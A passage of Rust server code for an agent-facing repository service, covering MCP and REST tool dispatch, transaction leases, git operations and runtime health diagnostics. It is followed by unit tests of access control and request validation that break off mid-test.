            crate::git_clone::CloneError::Exists(message) => RestError::conflict(message),
            crate::git_clone::CloneError::Failed(message) => {
                RestError::new(StatusCode::BAD_GATEWAY, "git_clone_failed", message)
            }
        })?;
        canonical_repo_root(&dest).inspect_err(|_| crate::git_clone::discard_checkout(&dest))
    }

    fn call_tool(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        tool: &str,
        params: &Value,
    ) -> Result<Value, RestError> {
        if params.get("tx_id").is_some() {
            return Err(RestError::new(
                StatusCode::NOT_IMPLEMENTED,
                "not_implemented",
                "tx_id overlay reads are only available over MCP",
            ));
        }
        let handle = repo_handle(self, repo_id)?;
        if tool == deps::INSTALL_PACKAGES_TOOL {
            // Writes: its commit runs on the runtime's ONE writer connection, not this read one.
            return deps::install_packages_on_runtime(self, &handle, claims, params);
        }
        if sace_mcp::branches::BRANCH_TOOLS.contains(&tool) {
            return branch_tool_on_runtime(&handle, claims, tool, params);
        }
        let mut store = SqliteStore::open(&handle.entry().db_path, READ_STORE_CACHE_CAP)
            .map_err(|e| RestError::unavailable(format!("cannot open repo `{repo_id}`: {e}")))?;
        let mut server =
            McpServer::new(1, MAX_TOOL_WARNINGS).with_agent_id(claims.agent_id.as_str());
        // `include_deps` / `read_dependency` read the repo's lockfiles (never written).
        if let Some(root) = &handle.entry().repo_root {
            server = server.with_repo_root(root.clone());
        }
        let request = ToolRequest {
            session_id: claims.agent_id.clone(),
            tool: tool.to_string(),
            params: params.clone(),
        };
        let started_ms = self.clock.now_ms();
        let response = server.handle(&mut store, handle.adapter().as_ref(), &request);
        crate::metrics::ServerMetrics::inc(&self.metrics.reads_total);
        self.metrics
            .read_duration_ms
            .observe_ms(self.clock.now_ms().saturating_sub(started_ms));
        if response.ok {
            Ok(response.result)
        } else {
            let message = response
                .result
                .get("error")
                .and_then(Value::as_str)
                .unwrap_or("tool call failed");
            Err(RestError::from_tool_error(message))
        }
    }

    fn call_tx_tool(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        tx_id: &str,
        tool: &str,
        params: &Value,
    ) -> Result<Value, RestError> {
        let handle = repo_handle(self, repo_id)?;
        let engine_tx = handle
            .mcp()
            .leases_snapshot()
            .into_iter()
            .find(|(_, link)| link.durable_tx_id == tx_id)
            .map(|(engine_tx, _)| engine_tx)
            .ok_or_else(|| {
                RestError::conflict(format!(
                    "transaction `{tx_id}` has no staged MCP transaction: REST `POST /tx` only \
                     opens a lease; stage edits over MCP (`begin_tx`, `write_symbol`, ...) and \
                     use the durable id it returns (`lease.durable_tx_id`)"
                ))
            })?;
        let mut arguments = params.clone();
        if let Some(obj) = arguments.as_object_mut() {
            obj.insert("tx_id".into(), json!(engine_tx));
        }
        let msg = json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": { "name": tool, "arguments": arguments },
        });
        let session = format!("rest:{}", claims.agent_id);
        let reply = crate::mcp_http::McpBackend::handle_authenticated_jsonrpc(
            handle.as_ref(),
            &session,
            &msg,
            claims,
        )
        .ok_or_else(|| RestError::internal(format!("`{tool}` produced no reply")))?;
        if let Some(error) = reply.get("error") {
            if let Some(refusal) = RestError::policy_denied(error) {
                return Err(refusal);
            }
            let message = error
                .get("message")
                .and_then(Value::as_str)
                .unwrap_or("tool call failed");
            let status = match error.get("code").and_then(Value::as_i64) {
                Some(crate::mcp_http::rpc_code::LEASE_EXPIRED) => 410,
                Some(crate::mcp_http::rpc_code::TX_BUSY) => 409,
                Some(crate::mcp_http::rpc_code::OVERLOADED) => 429,
                _ => 500,
            };
            return Err(RestError::from_status(status, message));
        }
        let response = crate::mcp_http::tool_response(&reply)
            .ok_or_else(|| RestError::internal(format!("`{tool}` reply has no tool result")))?;
        if response.get("ok").and_then(Value::as_bool) == Some(true) {
            Ok(response.get("result").cloned().unwrap_or(Value::Null))
        } else {
            let message = response
                .pointer("/result/error")
                .and_then(Value::as_str)
                .unwrap_or("tool call failed");
            Err(RestError::from_tool_error(message))
        }
    }

    fn begin_tx(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        request: &BeginTxRequest,
    ) -> Result<DurableTxMeta, RestError> {
        let handle = repo_handle(self, repo_id)?;
        let base = resolve_snapshot(handle.store(), request.git_ref.as_deref().unwrap_or("main"))?;
        let tx_store = handle.tx_store();
        let lease_ms = request
            .lease_ms
            .unwrap_or_else(|| tx_store.default_lease_ms());
        tx_store
            .begin_tx(&claims.agent_id, &base, lease_ms)
            .map_err(|e| tx_store_error(&e))
    }

    fn get_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
        let handle = repo_handle(self, repo_id)?;
        find_tx(&handle, tx_id)
    }

    fn heartbeat_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
        let handle = repo_handle(self, repo_id)?;
        let owner = find_tx(&handle, tx_id)?.agent_id;
        let tx_store = handle.tx_store();
        tx_store
            .heartbeat(tx_id, &owner, tx_store.default_lease_ms())
            .map_err(|e| tx_store_error(&e))
    }

    fn abort_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
        let handle = repo_handle(self, repo_id)?;
        let owner = find_tx(&handle, tx_id)?.agent_id;
        handle
            .tx_store()
            .abort_tx(tx_id, &owner)
            .map_err(|e| tx_store_error(&e))
    }

    fn git_defaults(&self, repo_id: &str) -> Result<sace_mcp::repo_config::GitBridge, RestError> {
        let handle = repo_handle(self, repo_id)?;
        handle
            .mcp()
            .git_bridge_strict(handle.store().as_ref())
            .map_err(RestError::conflict)
    }

    fn git_status(
        &self,
        repo_id: &str,
        target_ref: &str,
        tracking_ref: &str,
    ) -> Result<GitStatus, RestError> {
        let handle = repo_handle(self, repo_id)?;
        git::status_from_store(handle.store().as_ref(), target_ref, tracking_ref)
    }

    fn git_pull(
        &self,
        repo_id: &str,
        claims: &AgentClaims,
        params: &GitPullParams,
    ) -> Result<Value, RestError> {
        git::pull_on_runtime(self, repo_id, claims, params)
    }

    fn git_pr(
        &self,
        repo_id: &str,
        request: &sace_git::pr::ExportPrRequest,
    ) -> Result<sace_git::pr::ExportPrReport, RestError> {
        git::export_pr_on_runtime(self, repo_id, request)
    }

    fn add_adapters(
        &self,
        repo_id: &str,
        _claims: &AgentClaims,
        request: AddAdaptersRequest,
    ) -> Result<AddAdaptersOutcome, RestError> {
        self.registry
            .add_adapters(repo_id, request)
            .map_err(|e| promotion_error(&e))
    }

    fn reload(&self) -> Result<Value, RestError> {
        let outcome = self.reload_admin_files();
        let tokens = match &outcome.tokens {
            Ok(reloaded) => json!({ "reloaded": reloaded, "count": outcome.token_count }),
            Err(e) => json!({ "error": e, "count": outcome.token_count }),
        };
        let repos = match &outcome.repos {
            Ok(report) => json!(report),
            Err(e) => json!({ "error": e }),
        };
        if outcome.tokens.is_err() || outcome.repos.is_err() {
            return Err(RestError::new(
                StatusCode::UNPROCESSABLE_ENTITY,
                "reload_rejected",
                format!("live state kept; tokens: {tokens}; repos: {repos}"),
            ));
        }
        Ok(json!({ "ok": true, "tokens": tokens, "repos": repos }))
    }
}

/// Entry cache of the per-call read connection [`AppState`] opens for REST tool calls.
const READ_STORE_CACHE_CAP: usize = 4;

/// Piggybacked stale-contract warnings kept per REST tool call.
const MAX_TOOL_WARNINGS: usize = 32;

fn repo_summary(entry: RepoEntry) -> RepoSummary {
    RepoSummary {
        auto_sync: crate::auto_sync::status(&entry),
        repo_id: entry.repo_id,
        db_path: entry.db_path.display().to_string(),
        repo_root: entry.repo_root.map(|p| p.display().to_string()),
    }
}

fn registry_error(err: &RegistryError) -> RestError {
    let message = err.to_string();
    match err {
        RegistryError::InvalidRepoId(_)
        | RegistryError::DbPathMismatch { .. }
        | RegistryError::NoAdapters(_)
        | RegistryError::InvalidAdapterSpec { .. } => RestError::bad_request(message),
        RegistryError::NotFound(_) => RestError::not_found(message),
        RegistryError::AlreadyRegistered(_)
        | RegistryError::AlreadyImported(_)
        | RegistryError::Busy(_) => RestError::conflict(message),
        RegistryError::Adapter(_) => {
            RestError::new(StatusCode::UNPROCESSABLE_ENTITY, "import_failed", message)
        }
        RegistryError::Pin(_) => RestError::new(
            StatusCode::UNPROCESSABLE_ENTITY,
            "adapter_pin_failed",
            message,
        ),
        RegistryError::Saturated { .. } => RestError::unavailable(message),
        _ => RestError::internal(message),
    }
}

fn tx_store_error(err: &TxStoreError) -> RestError {
    RestError::from_status(err.http_status(), err.to_string())
}

fn repo_handle(state: &AppState, repo_id: &str) -> Result<Arc<RepoHandle>, RestError> {
    state
        .registry
        .open_or_get(repo_id)
        .map_err(|e| registry_error(&e))
}

/// Run a branch tool on the repo's shared MCP runtime (its ONE writer connection and the
/// `CommitEngine` holding every open MCP tx), so `delete_branch` sees in-flight transactions
/// and no second writer races the WAL. The session key is REST-scoped (`rest:<agent>`) so it
/// never consumes the agent's MCP session warnings.
fn branch_tool_on_runtime(
    handle: &RepoHandle,
    claims: &AgentClaims,
    tool: &str,
    params: &Value,
) -> Result<Value, RestError> {
    use crate::mcp_http::McpBackend as _;
    let msg = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/call",
        "params": { "name": tool, "arguments": params },
    });
    let reply = handle
        .handle_authenticated_jsonrpc(&format!("rest:{}", claims.agent_id), &msg, claims)
        .ok_or_else(|| RestError::internal(format!("`{tool}` produced no reply")))?;
    if let Some(error) = reply.get("error") {
        if let Some(refusal) = RestError::policy_denied(error) {
            return Err(refusal);
        }
        let message = error
            .get("message")
            .and_then(Value::as_str)
            .unwrap_or("tool call failed");
        return Err(RestError::from_tool_error(message));
    }
    let text = reply
        .pointer("/result/content/0/text")
        .and_then(Value::as_str)
        .ok_or_else(|| RestError::internal(format!("`{tool}` reply has no content")))?;
    let response: Value = serde_json::from_str(text)
        .map_err(|e| RestError::internal(format!("`{tool}` reply is not JSON: {e}")))?;
    let result = response.get("result").cloned().unwrap_or(Value::Null);
    if response.get("ok").and_then(Value::as_bool) == Some(true) {
        Ok(result)
    } else {
        let message = result
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("tool call failed");
        Err(RestError::from_tool_error(message))
    }
}

/// Snapshot id at a ref name (or a commit id).
fn resolve_snapshot(store: &SqliteStore, git_ref: &str) -> Result<String, RestError> {
    let commit = match store.get_ref(git_ref) {
        Ok(commit_id) => store.get_commit(&commit_id),
        Err(_) => store.get_commit(git_ref),
    }
    .map_err(|e| RestError::not_found(format!("cannot resolve ref `{git_ref}`: {e}")))?;
    Ok(commit.snapshot_id)
}

/// Authoritative tx metadata (an expired lease is `410`), whoever owns it.
fn find_tx(handle: &RepoHandle, tx_id: &str) -> Result<DurableTxMeta, RestError> {
    let tx_store = handle.tx_store();
    let owner = tx_store
        .list_active(None)
        .map_err(|e| tx_store_error(&e))?
        .into_iter()
        .find(|meta| meta.tx_id == tx_id)
        .ok_or_else(|| RestError::not_found(format!("transaction not found: {tx_id}")))?;
    tx_store
        .load_tx(tx_id, &owner.agent_id)
        .map(|tx| tx.meta)
        .map_err(|e| tx_store_error(&e))
}

/// Parse `VmRSS:` (KiB) from Linux `/proc/self/status` text into bytes.
#[cfg(any(target_os = "linux", test))]
pub(crate) fn parse_proc_status_vm_rss_bytes(text: &str) -> Option<u64> {
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("VmRSS:") {
            let kib = rest.split_whitespace().next()?.parse::<u64>().ok()?;
            return Some(kib.saturating_mul(1_024));
        }
    }
    None
}

/// Server process RSS from `/proc/self/status` (`VmRSS`) on Linux; `None` on other platforms.
fn read_server_rss_bytes() -> Option<u64> {
    #[cfg(target_os = "linux")]
    {
        std::fs::read_to_string("/proc/self/status")
            .ok()
            .as_deref()
            .and_then(parse_proc_status_vm_rss_bytes)
    }
    #[cfg(not(target_os = "linux"))]
    {
        None
    }
}

fn is_loopback_bind_addr(address: &str) -> bool {
    address
        .parse::<std::net::SocketAddr>()
        .is_ok_and(|addr| addr.ip().is_loopback())
}

fn collect_health_diagnostics(state: &AppState, claims: Option<&AgentClaims>) -> Value {
    const MIB: u64 = 1024 * 1024;
    let now_ms = state.clock.now_ms();
    let rss_bytes = read_server_rss_bytes();
    let mem_snap = crate::pressure::MemorySnapshot::capture(
        &crate::pressure::SystemPressureSampler::default(),
    );
    let scheduler = &state.registry.config().scheduler;
    let budget = scheduler.snapshot();
    let allowed = |id: &str| claims.is_none_or(|agent| agent.can_access(id, Role::Read));
    let mut compile_queue_depth = 0_usize;
    let mut compile_active_workers = 0_usize;
    let mut compile_worker_capacity = 0_usize;
    let mut open_handles = std::collections::BTreeMap::new();
    for handle in state.registry.open_repo_handles_snapshot() {
        if !allowed(handle.repo_id()) {
            continue;
        }
        let pool = handle.compiler_pool();
        compile_queue_depth += pool.queued();
        compile_active_workers += pool.active_workers();
        compile_worker_capacity += pool.max_workers();
        open_handles.insert(handle.repo_id().to_owned(), handle);
    }
    let mut active_txs = 0_u64;
    let mut healthy_repos = 0_u64;
    let mut degraded_repos = 0_u64;
    let mut degraded_adapters = Vec::new();
    let mut failed_syncs = Vec::new();
    let mut repo_items = Vec::new();
    for entry in state.registry.list() {
        if !allowed(&entry.repo_id) {
            continue;
        }
        let handle = open_handles.get(&entry.repo_id);
        let (db_health, repo_txs) = match SqliteStore::open_status_reader(&entry.db_path) {
            Ok(store) => match store.status_live_leases(now_ms) {
                Ok(leases) => ("healthy", leases),
                Err(_) => ("unavailable", 0),
            },
            Err(_) if !entry.db_path.exists() => ("uninitialized", 0),
            Err(_) => ("unavailable", 0),
        };
        let mem_txs = handle.map_or(0, |h| h.active_txs() as u64);
        let repo_active_txs = repo_txs.max(mem_txs);
        active_txs = active_txs.saturating_add(repo_active_txs);
        let mut repo_degraded_adapters = Vec::new();
        if let Some(handle) = handle {
            for (language, health) in handle.adapter_health() {
                if !matches!(health, "healthy" | "idle" | "unknown") {
                    repo_degraded_adapters.push(json!({ "language": language, "health": health }));
                    degraded_adapters.push(json!({
                        "repo_id": entry.repo_id,
                        "language": language,
                        "health": health,
                    }));
                }
            }
        }
        let sync_error = crate::auto_sync::status(&entry)
            .and_then(|sync| sync.get("last").cloned())
            .and_then(|last| {
                (last["outcome"].as_str() == Some("error") || last["error"].is_string()).then(
                    || {
                        last["error"]
                            .as_str()
                            .unwrap_or("auto-sync failed")
                            .to_owned()
                    },
                )
            });
        let sync_failed = sync_error.is_some();
        if let Some(ref err_msg) = sync_error {
            failed_syncs.push(json!({ "repo_id": entry.repo_id, "error": err_msg }));
        }
        let repo_degraded =
            db_health == "unavailable" || !repo_degraded_adapters.is_empty() || sync_failed;
        if repo_degraded {
            degraded_repos += 1;
        } else {
            healthy_repos += 1;
        }
        repo_items.push(json!({
            "repo_id": entry.repo_id,
            "db_health": db_health,
            "active_txs": repo_active_txs,
            "degraded_adapters": repo_degraded_adapters,
            "sync_failed": sync_failed,
            "sync_error": sync_error,
        }));
    }
    let cgroup_version = mem_snap.cgroup.map(|cg| match cg.version {
        crate::pressure::CgroupVersion::V2 => "v2",
        crate::pressure::CgroupVersion::V1 => "v1",
    });
    let cgroup_limit_bytes = mem_snap.cgroup.and_then(|cg| match cg.effective_limit {
        crate::pressure::CgroupMemoryMax::Bytes(bytes) => Some(bytes),
        crate::pressure::CgroupMemoryMax::Unlimited => None,
    });
    let cgroup_current_bytes = mem_snap.cgroup.and_then(|cg| cg.current_bytes);
    let cgroup_working_set_bytes = mem_snap.cgroup.and_then(|cg| cg.working_set_bytes);
    let overall_degraded =
        degraded_repos > 0 || budget.level == crate::pressure::PressureLevel::Red;
    json!({
        "ok": true,
        "status": if overall_degraded { "degraded" } else { "healthy" },
        "sampled_at_ms": now_ms,
        "process": {
            "rss_bytes": rss_bytes,
            "rss_mb": rss_bytes.map(|b| b / MIB),
        },
        "memory": {
            "host_total_mb": mem_snap.host.map(|h| h.total_mb),
            "host_available_mb": mem_snap.host.map(|h| h.available_mb),
            "cgroup_version": cgroup_version,
            "cgroup_limit_bytes": cgroup_limit_bytes,
            "cgroup_current_bytes": cgroup_current_bytes,
            "cgroup_working_set_bytes": cgroup_working_set_bytes,
            "cgroup_working_set_mb": cgroup_working_set_bytes.map(|b| b / MIB),
            "mem_psi_hundredths": mem_snap.sample.map(|s| s.mem_psi_hundredths),
            "cpu_psi_hundredths": mem_snap.sample.map(|s| s.cpu_psi_hundredths),
            "pressure_level": budget.level.name(),
            "budget_used_mb": budget.used_mb,
            "budget_effective_mb": budget.effective_budget_mb,
            "budget_static_mb": budget.static_budget_mb,
        },
        "queues": {
            "compile_queue_depth": compile_queue_depth,
            "compile_active_workers": compile_active_workers,
            "compile_worker_capacity": compile_worker_capacity,
            "compile_slots": budget.compile_slots,
            "free_compile_slots": budget.free_compile_slots,
            "active_heavy_jobs": budget.active_heavy_jobs,
            "fast_ast_active": budget.fast_active,
            "compile_admitted_total": scheduler.admitted_total(crate::scheduler::JobLane::Compile),
            "compile_rejected_total": scheduler.rejected_total(crate::scheduler::JobLane::Compile),
            "test_admitted_total": scheduler.admitted_total(crate::scheduler::JobLane::Test),
            "test_rejected_total": scheduler.rejected_total(crate::scheduler::JobLane::Test),
            "active_txs": active_txs,
        },
        "repos": {
            "total": healthy_repos + degraded_repos,
            "healthy": healthy_repos,
            "degraded": degraded_repos,
            "degraded_adapters": degraded_adapters,
            "failed_syncs": failed_syncs,
            "items": repo_items,
        },
    })
}

/// `GET /v1/health/diagnostics`: structured runtime diagnostics for `sace status` and
/// `sace doctor --runtime` (#304). Auth policy matches `/v1/status`.
async fn health_diagnostics(State(state): State<AppState>, headers: HeaderMap) -> Response {
    let requires_token = !is_loopback_bind_addr(&state.config.bind_addr)
        || headers.contains_key(header::AUTHORIZATION);
    let claims = if requires_token {
        authorize(&state, &headers, Role::Read, None).map(Some)
    } else {
        Ok(None)
    };
    let mut response = match claims {
        Err(error) => error.into_response(),
        Ok(claims) => {
            let collect = move || collect_health_diagnostics(&state, claims.as_ref());
            match tokio::task::spawn_blocking(collect).await {
                Ok(snapshot) => Json(snapshot).into_response(),
                Err(_) => RestError::internal("diagnostics collection failed").into_response(),
            }
        }
    };
    response
        .headers_mut()
        .insert(header::CACHE_CONTROL, HeaderValue::from_static("no-store"));
    response
}

#[cfg(test)]
mod tests {
    use super::*;
    use axum::body::Body;
    use axum::http::Request;
    use http_body_util::BodyExt;
    use std::collections::{BTreeMap, BTreeSet};
    use std::sync::{Arc, Mutex};
    use tower::ServiceExt;

    #[derive(Debug, Default)]
    struct FakeState {
        tokens: BTreeMap<String, AgentClaims>,
        repos: Vec<RepoSummary>,
        txs: BTreeMap<String, DurableTxMeta>,
        expired: BTreeSet<String>,
        calls: Vec<(String, String, Value)>,
        rate_limited: BTreeSet<String>,
        unhealthy: bool,
        now_ms: u64,
        next_tx: u64,
    }

    #[derive(Debug, Clone, Default)]
    struct Fake(Arc<Mutex<FakeState>>);

    impl Fake {
        fn with<R>(&self, f: impl FnOnce(&mut FakeState) -> R) -> R {
            f(&mut self.0.lock().unwrap())
        }

        fn last_call(&self) -> (String, String, Value) {
            self.with(|s| s.calls.last().cloned().unwrap())
        }
    }

    impl RestBackend for Fake {
        fn authenticate(&self, bearer_token: &str) -> Option<AgentClaims> {
            self.with(|s| s.tokens.get(bearer_token).cloned())
        }

        fn admit(&self, claims: &AgentClaims) -> Result<(), RestError> {
            if self.with(|s| s.rate_limited.contains(&claims.agent_id)) {
                Err(RestError::rate_limited("slow down"))
            } else {
                Ok(())
            }
        }

        fn readiness(&self) -> Result<Readiness, RestError> {
            self.with(|s| {
                if s.unhealthy {
                    Err(RestError::unavailable("registry unhealthy"))
                } else {
                    Ok(Readiness {
                        repo_count: s.repos.len(),
                        token_count: s.tokens.len(),
                    })
                }
            })
        }

        fn list_repos(&self) -> Vec<RepoSummary> {
            self.with(|s| s.repos.clone())
        }

        fn register_repo(&self, request: &RegisterRepoRequest) -> Result<RepoSummary, RestError> {
            self.with(|s| {
                if s.repos.iter().any(|r| r.repo_id == request.repo_id) {
                    return Err(RestError::conflict("repo already registered"));
                }
                let repo = RepoSummary {
                    auto_sync: None,
                    repo_id: request.repo_id.clone(),
                    db_path: request.db_path.as_ref().map_or_else(
                        || format!("{}.sace.db", request.repo_id),
                        |p| p.display().to_string(),
                    ),
                    repo_root: request.repo_root.as_ref().map(|p| p.display().to_string()),
                };
                s.repos.push(repo.clone());
                Ok(repo)
            })
        }

        fn call_tool(
            &self,
            repo_id: &str,
            _claims: &AgentClaims,
            tool: &str,
            params: &Value,
        ) -> Result<Value, RestError> {
            self.with(|s| {
                if !s.repos.iter().any(|r| r.repo_id == repo_id) {
                    return Err(RestError::not_found(format!("unknown repo `{repo_id}`")));
                }
                s.calls
                    .push((repo_id.to_string(), tool.to_string(), params.clone()));
                if params.get("symbol_id").and_then(Value::as_str) == Some("sym_missing") {
                    return Err(RestError::from_tool_error("symbol not found: sym_missing"));
                }
                Ok(json!({ "tool": tool, "echo": params }))
            })
        }

        fn begin_tx(
            &self,
            _repo_id: &str,
            claims: &AgentClaims,
            request: &BeginTxRequest,
        ) -> Result<DurableTxMeta, RestError> {
            self.with(|s| {
                s.next_tx += 1;
                let tx = DurableTxMeta {
                    tx_id: format!("tx-{}", s.next_tx),
                    agent_id: claims.agent_id.clone(),
                    base_snapshot_id: "snap0".to_string(),
                    tx_version: 0,
                    lease_expires_at_ms: s.now_ms + request.lease_ms.unwrap_or(1000),
                };
                s.txs.insert(tx.tx_id.clone(), tx.clone());
                Ok(tx)
            })
        }

        fn get_tx(&self, _repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            self.with(|s| {
                if s.expired.contains(tx_id) {
                    return Err(RestError::lease_expired(format!(
                        "lease of {tx_id} expired"
                    )));
                }
                s.txs
                    .get(tx_id)
                    .cloned()
                    .ok_or_else(|| RestError::not_found(format!("transaction not found: {tx_id}")))
            })
        }

        fn heartbeat_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            self.get_tx(repo_id, tx_id)?;
            self.with(|s| {
                let now = s.now_ms;
                let tx = s.txs.get_mut(tx_id).unwrap();
                tx.tx_version += 1;
                tx.lease_expires_at_ms = now + 5000;
                Ok(tx.clone())
            })
        }

        fn abort_tx(&self, repo_id: &str, tx_id: &str) -> Result<DurableTxMeta, RestError> {
            self.get_tx(repo_id, tx_id)?;
            self.with(|s| Ok(s.txs.remove(tx_id).unwrap()))
        }

        fn add_adapters(
            &self,
            repo_id: &str,
            _claims: &AgentClaims,
            request: AddAdaptersRequest,
        ) -> Result<AddAdaptersOutcome, RestError> {
            self.with(|s| {
                if !s.repos.iter().any(|r| r.repo_id == repo_id) {
                    return Err(promotion_error(&PromotionError::RepoNotFound(
                        repo_id.to_string(),
                    )));
                }
                s.calls.push((
                    repo_id.to_string(),
                    "add_adapters".to_string(),
                    json!({
                        "adapters": promote::specs_json(&request.adapters),
                        "promote": request.promote,
                        "agent_id": request.agent_id,
                    }),
                ));
                match request.adapters[0].0.as_str() {
                    "text" => Err(promotion_error(&PromotionError::AlreadyRegistered {
                        repo_id: repo_id.to_string(),
                        language: "text".into(),
                    })),
                    "mangled" => Err(promotion_error(&PromotionError::Failed {
                        path: "db/schema.sql".into(),
                        reason: "byte-exact gate: `db/schema.sql` differs at byte 3".into(),
                    })),
                    _ => Ok(AddAdaptersOutcome {
                        repo_id: repo_id.to_string(),
                        adapters_added: request.adapters.clone(),
                        adapters: request.adapters,
                        promoted_containers: Vec::new(),
                        symbols_created: 0,
                        commit_id: Some("c1".into()),
                    }),
                }
            })
        }
    }

    fn claims(agent_id: &str, role: Role, repos: &[&str]) -> AgentClaims {
        AgentClaims {
            agent_id: agent_id.to_string(),
            role,
            repos: repos.iter().map(ToString::to_string).collect(),
            allow_paths: Vec::new(),
            deny_paths: Vec::new(),
            allow_protected: false,
        }
    }

    fn fixture() -> (Fake, Router) {
        let fake = Fake::default();
        fake.with(|s| {
            s.now_ms = 10_000;
            for (token, c) in [
                ("admin-tok", claims("admin", Role::Admin, &["*"])),
                ("reader-tok", claims("reader", Role::Read, &["alpha"])),
                ("committer-tok", claims("agent-a", Role::Commit, &["alpha"])),
                ("other-tok", claims("agent-b", Role::Commit, &["alpha"])),
                ("limited-tok", claims("spammer", Role::Read, &["*"])),
            ] {
                s.tokens.insert(token.to_string(), c);
            }
            s.rate_limited.insert("spammer".to_string());
            for id in ["alpha", "beta"] {
                s.repos.push(RepoSummary {
                    auto_sync: None,
                    repo_id: id.to_string(),
                    db_path: format!("/data/{id}.sace.db"),
                    repo_root: None,
                });
            }
        });
        let app = router::<Fake>().with_state(fake.clone());
        (fake, app)
    }

    async fn send_raw(
        app: &Router,
        method: &str,
        uri: &str,
        auth: Option<&str>,
        body: Option<&str>,
    ) -> Response {
        let mut request = Request::builder().method(method).uri(uri);
        if let Some(auth) = auth {
            request = request.header(header::AUTHORIZATION, auth);
        }
        let body = body.map_or_else(Body::empty, |b| Body::from(b.to_string()));
        app.clone()
            .oneshot(request.body(body).unwrap())
            .await
            .unwrap()
    }

    async fn send(
        app: &Router,
        method: &str,
        uri: &str,
        token: Option<&str>,
        body: Option<&str>,
    ) -> (StatusCode, Value) {
        let auth = token.map(|t| format!("Bearer {t}"));
        let response = send_raw(app, method, uri, auth.as_deref(), body).await;
        let status = response.status();
        let bytes = response.into_body().collect().await.unwrap().to_bytes();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }

    fn assert_error(body: &Value, code: &str) {
        assert_eq!(body["ok"], json!(false), "{body}");
        assert_eq!(body["error"]["code"], json!(code), "{body}");
        assert!(body["error"]["message"].is_string(), "{body}");
    }

    #[tokio::test]
    async fn add_adapters_rbac_validation_and_errors() {
        let (fake, app) = fixture();
        fake.with(|s| {
            s.tokens.insert(
                "repo-admin-tok".into(),
                claims("alpha-admin", Role::Admin, &["alpha"]),
            );
        });
        let uri = "/v1/repos/alpha/adapters";
        let sql = Some(r#"{"adapters":["sql=builtin"]}"#);
        // 401 / 403 BEFORE the body is read (a garbage body never turns into a 400).
        let (status, body) = send(&app, "POST", uri, None, Some("not json")).await;
        assert_eq!(status, StatusCode::UNAUTHORIZED);
        assert_error(&body, "unauthorized");
        let (status, _) = send(&app, "POST", uri, Some("bogus"), Some("not json")).await;
        assert_eq!(status, StatusCode::UNAUTHORIZED);
        for token in ["reader-tok", "committer-tok"] {
            let (status, body) = send(&app, "POST", uri, Some(token), Some("not json")).await;
            assert_eq!(status, StatusCode::FORBIDDEN, "{token}");
            assert_error(&body, "forbidden");
        }
        let (status, _) = send(
            &app,
            "POST",
            "/v1/repos/beta/adapters",
            Some("repo-admin-tok"),
            sql,
        )
        .await;
        assert_eq!(status, StatusCode::FORBIDDEN, "admin of another repo");
        // A stdio command adapter needs a `*` admin; a builtin is fine for a repo admin.
        let go = Some(r#"{"adapter":"go=/opt/sace/bin/sace-adapter-go"}"#);
        let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), go).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(
            body["error"]["message"].as_str().unwrap().contains("`*`"),
            "{body}"
        );
        let mixed = Some(r#"{"adapters":["sql=builtin","go=[\"/opt/go\",\"--x\"]"]}"#);
        let (status, _) = send(&app, "POST", uri, Some("repo-admin-tok"), mixed).await;
        assert_eq!(status, StatusCode::FORBIDDEN);
        assert!(
            fake.with(|s| s.calls.is_empty()),
            "nothing reached the backend"
        );

        // 400: body / spec validation.
        for bad in [
            "",
            "not json",
            "{}",
            r#"{"adapters":[]}"#,
            r#"{"adapters":["sql"]}"#,
            r#"{"adapters":["sql=builtin","sql=builtin"]}"#,
            r#"{"adapters":["lua=builtin"]}"#,
            r#"{"adapters":["sql=builtin"],"adapter":"css=builtin"}"#,
            r#"{"adapters":["sql=builtin"],"bogus":1}"#,
            r#"{"adapters":["sql=builtin"],"agent_id":"  "}"#,
        ] {
            let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), Some(bad)).await;
            assert_eq!(status, StatusCode::BAD_REQUEST, "{bad}: {body}");
            assert_error(&body, "bad_request");
        }
        let (status, _) = send(
            &app,
            "POST",
            "/v1/repos/.hidden/adapters",
            Some("admin-tok"),
            sql,
        )
        .await;
        assert_eq!(status, StatusCode::BAD_REQUEST);

        // 404 / 409 / 422 from the backend, with `path` + `reason` on the 422.
        let (status, body) = send(
            &app,
            "POST",
            "/v1/repos/gamma/adapters",
            Some("admin-tok"),
            sql,
        )
        .await;
        assert_eq!(status, StatusCode::NOT_FOUND);
        assert_error(&body, "not_found");
        let text = Some(r#"{"adapter":"text=builtin-text-is-a-command"}"#);
        let (status, body) = send(&app, "POST", uri, Some("admin-tok"), text).await;
        assert_eq!(status, StatusCode::CONFLICT);
        assert_error(&body, "conflict");
        let mangled = Some(r#"{"adapter":"mangled=/bin/mangler"}"#);
        let (status, body) = send(&app, "POST", uri, Some("admin-tok"), mangled).await;
        assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY);
        assert_error(&body, "promotion_failed");
        assert_eq!(body["error"]["path"], json!("db/schema.sql"));
        assert!(
            body["error"]["reason"]
                .as_str()
                .unwrap()
                .contains("byte-exact")
        );

        // 200: defaults (promote = true, author = token agent) and explicit overrides.
        let (status, body) = send(&app, "POST", uri, Some("repo-admin-tok"), sql).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert_eq!(body["ok"], json!(true));
        assert_eq!(body["repo_id"], json!("alpha"));
        assert_eq!(body["commit_id"], json!("c1"));
        assert_eq!(
            body["adapters_added"],
            json!([{ "language": "sql", "command": ["builtin"] }])
        );
        let (_, tool, params) = fake.last_call();
        assert_eq!(tool, "add_adapters");
        assert_eq!(params["promote"], json!(true));
        assert_eq!(params["agent_id"], json!("alpha-admin"));
        let explicit = Some(
